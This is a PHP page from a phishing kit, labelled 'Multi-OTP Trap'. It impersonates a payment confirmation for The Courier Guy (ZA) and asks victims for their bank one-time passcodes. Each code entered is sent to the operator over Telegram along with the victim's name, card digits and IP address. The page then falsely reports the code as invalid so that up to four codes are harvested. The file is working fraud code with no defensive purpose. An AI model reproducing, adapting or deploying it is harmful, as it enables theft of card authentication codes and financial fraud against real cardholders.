<?php
/**
 * default.php - [Step 4: Multi-OTP Trap]
 * Coded by: L'Bichir
 */

// 1. Setup Session Counter
$current_try = $_SESSION['otp_tries'] ?? 0;

$otp_error = false;
$card_num = $_SESSION['cc_num'] ?? '0000000000000000';
$card_display = substr($card_num, 0, 4) . ' **** **** ' . substr($card_num, -4);
$date = date("d M, Y");

// Detect Card Network Logo
$first_digit = substr($card_num, 0, 1);
$network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/2560px-Visa_Inc._logo.svg.png"; // Default Visa
if ($first_digit == '5') {
    $network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/1280px-Mastercard-logo.svg.png";
}

// 2. POST Handler (OTP Processing)
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['otp_code'])) {
    
    $_SESSION['otp_tries']++;
    $current_try = $_SESSION['otp_tries'];
    $otp_input = htmlspecialchars($_POST['otp_code']);

    // Log Attempt to Telegram (L'Hbrra d dhab)
    $msg = "📲 **TCG OTP HIT**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "🔢 Card: `".$card_display."`\n";
    $msg .= "🔑 **OTP (Try $current_try):** `".$otp_input."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    // Logic: 4 Attempts then Redirect
    if ($current_try >= 4) {
        echo "<script>window.location.href='index.php?p=donee';</script>";
        exit();
    } else {
        $otp_error = "The code you entered is invalid. A new code has been sent.";
    }
}
?>

<style>
    .auth-card {
        background: #fff; border-radius: 12px; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); overflow: hidden;
    }
    
    .net-header { padding: 20px; text-align: center; border-bottom: 1px solid #f5f5f5; }
    .net-header img { height: 35px; object-fit: contain; }

    .auth-body { padding: 30px; }

    /* Timer Ring Style */
    .timer-wrap { position: relative; width: 80px; height: 80px; margin: 0 auto 20px; }
    .timer-wrap svg { transform: rotate(-90deg); width: 80px; height: 80px; }
    .timer-wrap circle { fill: none; stroke-width: 4; }
    .timer-bg { stroke: #f0f0f0; }
    .timer-prog { stroke: var(--tcg-blue); stroke-dasharray: 238; stroke-dashoffset: 0; transition: 1s linear; }
    .timer-val { position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); font-weight: 800; font-size: 14px; color: var(--tcg-blue); }

    .details-tab { width: 100%; font-size: 13px; margin-bottom: 25px; border-collapse: collapse; }
    .details-tab td { padding: 8px 0; border-bottom: 1px solid #fafafa; }
    .label-cell { color: #888; }
    .val-cell { text-align: right; font-weight: 700; color: var(--tcg-blue); }

    /* OTP States */
    .state-box { padding: 20px; border-radius: 8px; text-align: center; margin-bottom: 20px; }
    #app-state { background: #f0f7ff; border: 1px solid #cce5ff; color: #004085; }
    #otp-state { display: none; }

    .otp-input {
        width: 100%; padding: 15px; font-size: 22px; text-align: center; letter-spacing: 8px;
        border: 2px solid #ddd; border-radius: 8px; font-family: monospace; font-weight: bold;
    }
    .otp-input:focus { border-color: var(--tcg-blue); outline: none; }

    .btn-confirm {
        background-color: var(--tcg-blue); color: white; border: none; width: 100%;
        padding: 15px; border-radius: 30px; font-size: 15px; font-weight: 700; cursor: pointer;
        margin-top: 20px; transition: 0.3s; text-transform: uppercase;
    }
    .btn-confirm:hover { background-color: var(--tcg-orange); }

    .err-msg { background: #fff1f0; color: #d8514d; padding: 10px; border-radius: 5px; font-size: 12px; margin-top: 15px; font-weight: 600; border: 1px solid #ffd1d1; }
</style>

<div class="auth-card">
    <div class="net-header">
        <img src="<?php echo $network_logo; ?>" alt="Network">
    </div>

    <div class="auth-body">
        <!-- THE RING -->
        <div class="timer-wrap">
            <svg>
                <circle class="timer-bg" cx="40" cy="40" r="38"></circle>
                <circle id="progRing" class="timer-prog" cx="40" cy="40" r="38"></circle>
            </svg>
            <div class="timer-val" id="timeTxt">01:00</div>
        </div>

        <table class="details-tab">
            <tr><td class="label-cell">Merchant</td><td class="val-cell">The Courier Guy (ZA)</td></tr>
            <tr><td class="label-cell">Amount</td><td class="val-cell"><?php echo $val_fee; ?></td></tr>
            <tr><td class="label-cell">Card Number</td><td class="val-cell"><?php echo $card_display; ?></td></tr>
        </table>

        <form method="POST" id="otpForm">
            <!-- STATE 1: LOADING / APP -->
            <div id="app-state" class="state-box">
                <i class="fa-solid fa-mobile-screen-button fa-beat" style="font-size: 24px; margin-bottom: 10px;"></i>
                <p style="font-size: 13px; font-weight: 600;">Action Required</p>
                <p style="font-size: 11px; opacity: 0.8;">Please approve the transaction via your banking app notification.</p>
            </div>

            <!-- STATE 2: OTP INPUT -->
            <div id="otp-state">
                <label style="display: block; font-size: 12px; font-weight: 700; color: #666; margin-bottom: 8px; text-align: center;">ENTER SECURE OTP</label>
                <input type="tel" name="otp_code" class="otp-input" placeholder="••••••" maxlength="8" required>
                
                <?php if($otp_error): ?>
                    <div class="err-msg"><i class="fa-solid fa-circle-exclamation"></i> <?php echo $otp_error; ?></div>
                <?php endif; ?>

                <button type="submit" class="btn-confirm">Confirm Payment</button>
                <p style="text-align: center; margin-top: 15px; font-size: 12px;"><a href="#" style="color: var(--tcg-blue); font-weight: 700;">Resend OTP</a></p>
            </div>
        </form>
    </div>
</div>

<script>
    // --- TIMER & UI SWITCH ---
    let time = 60;
    let limit = 30; // Seconds before showing OTP
    let ring = document.getElementById('progRing');
    let text = document.getElementById('timeTxt');
    let circ = 238; // 2 * PI * R (38)

    // Handle Persistent Errors
    let isError = <?php echo $otp_error ? 'true' : 'false'; ?>;
    if(isError) {
        document.getElementById('app-state').style.display = 'none';
        document.getElementById('otp-state').style.display = 'block';
        time = 0;
        ring.style.strokeDashoffset = circ;
        text.innerText = "00:00";
    }

    let itv = setInterval(() => {
        if(time <= 0 || isError) return;
        time--;

        let m = Math.floor(time / 60);
        let s = time % 60;
        text.innerText = (m < 10 ? "0"+m : m) + ":" + (s < 10 ? "0"+s : s);
        
        let offset = circ - (time / 60) * circ;
        ring.style.strokeDashoffset = offset;

        // Switch to OTP Input
        if((60 - time) >= 30) {
            document.getElementById('app-state').style.display = 'none';
            document.getElementById('otp-state').style.display = 'block';
        }

        if(time <= 0) clearInterval(itv);
    }, 1000);
</script>